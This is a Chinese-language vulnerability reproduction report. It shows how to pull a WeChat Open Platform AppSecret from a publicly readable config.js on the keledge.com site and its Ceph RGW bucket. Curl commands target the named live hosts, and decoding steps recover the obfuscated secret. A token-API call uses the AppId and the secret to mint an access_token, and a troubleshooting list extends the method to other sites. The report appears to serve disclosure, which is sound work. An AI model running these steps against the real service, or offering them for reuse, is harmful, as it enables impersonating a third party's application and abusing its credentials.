# 可知平台（keledge）前端 config.js 泄露微信开放平台 AppSecret

## 前置条件
无需任何身份/登录。目标站把微信开放平台**服务端凭据（AppSecret）硬编码在前端静态 JS**，任何访客均可读取并解码。同一份 config.js 在两个入口均匿名可读：主站 `www.keledge.com` 与 Ceph RGW S3 兼容桶 `iorg.keledge.com/keledge-zhangjiakou/`。

## 复现步骤

### 入口一：主站静态 JS
```bash
curl -s https://www.keledge.com/static/config.js | tail -c 700
```

### 入口二：Ceph RGW 桶匿名 GetObject
```bash
curl -s https://iorg.keledge.com/keledge-zhangjiakou/static/config.js
```
判据：HTTP 200 / Content-Length 7140 / Content-Type application/javascript。

对象级匿名可读佐证（确认是 S3 兼容对象存储且 GetObject 放行）：
```bash
curl -sI https://iorg.keledge.com/keledge-zhangjiakou/files/js/crypto-js.min.js
```
判据：200 / 70019B / application/javascript，响应头 `Server: Tengine` + `X-Amz-Request-Id: tx...-default` 确认 Ceph RGW。

匿名 ListObjects 对照（证明 ListBucket 拒绝、GetObject 放行，两者分离）：
```bash
curl -s "https://iorg.keledge.com/keledge-zhangjiakou/?list-type=2&max-keys=1000"
```
判据：502，Tengine「The proxy server received an invalid response from an upstream server」。（`?prefix`、`?acl` 同 502）

### 解码 \xHH 转义
文件为 javascript-obfuscator 混淆，字符串以 `\xHH` 十六进制转义（直接可读）。每个 `\xHH` → 对应字节，按 ASCII 拼接还原明文。尾部包含：
- `wxAppId`（解码 = `wx5fa2e7481b66b519`，公开）
- `wxAppSecret`（解码 = `<REDACTED>`，真实有效，服务端凭据）
- `wxCallBackUrl='http://www.keledge.com'`
- `baseUrl='http://gateway.keledge.com/transfer'`（API 网关地址）
- `cMapUrl='https://cdn.keledge.com/files/pdfjs-dist-2.0/cmaps/'`

### 验证 AppSecret 有效性（签 app access_token）
```bash
curl -s "https://api.weixin.qq.com/cgi-bin/token?grant_type=client_credential&appid=wx5fa2e7481b66b519&secret=<REDACTED>"
```
判据：HTTP 200 返回 `{"access_token":"...","expires_in":7200}`。secret 错误会返回 errcode（如 40013 invalid appsecret / 41004 appsecret missing）。

### 验证基础 API 权限（可选）
```bash
curl -s "https://api.weixin.qq.com/cgi-bin/getcallbackip?access_token=$TOKEN"
```
判据：返回 `{"ip_list":[...]}`。

## 失败常见原因
- 配置文件名不同：先抓首页 HTML 找 `<script src>` 引用，常见 `config.js` / `app-config.js` / `env.js` / `runtime-config.js`。
- 混淆不是 `\xHH` 而是 obfuscator.io 字符串数组：需先还原字符串表再搜。
- secret 已被轮换/失效：token 接口返回 errcode 40013。
- 本机有代理时回包可能被改写，必要时加 `--noproxy '*'`。
- 对象存储侧：ListObjects 502 不代表读不到对象，先对已知路径打 GetObject；GetObject 403 才说明对象级也私有。

## 影响
泄露的 AppSecret 可冒充该微信应用身份：签 app access_token、调用微信开放平台/公众号 API、结合 callBackUrl 进一步扩大暴露面。baseUrl 泄露 API 网关地址，可用于后续接口枚举。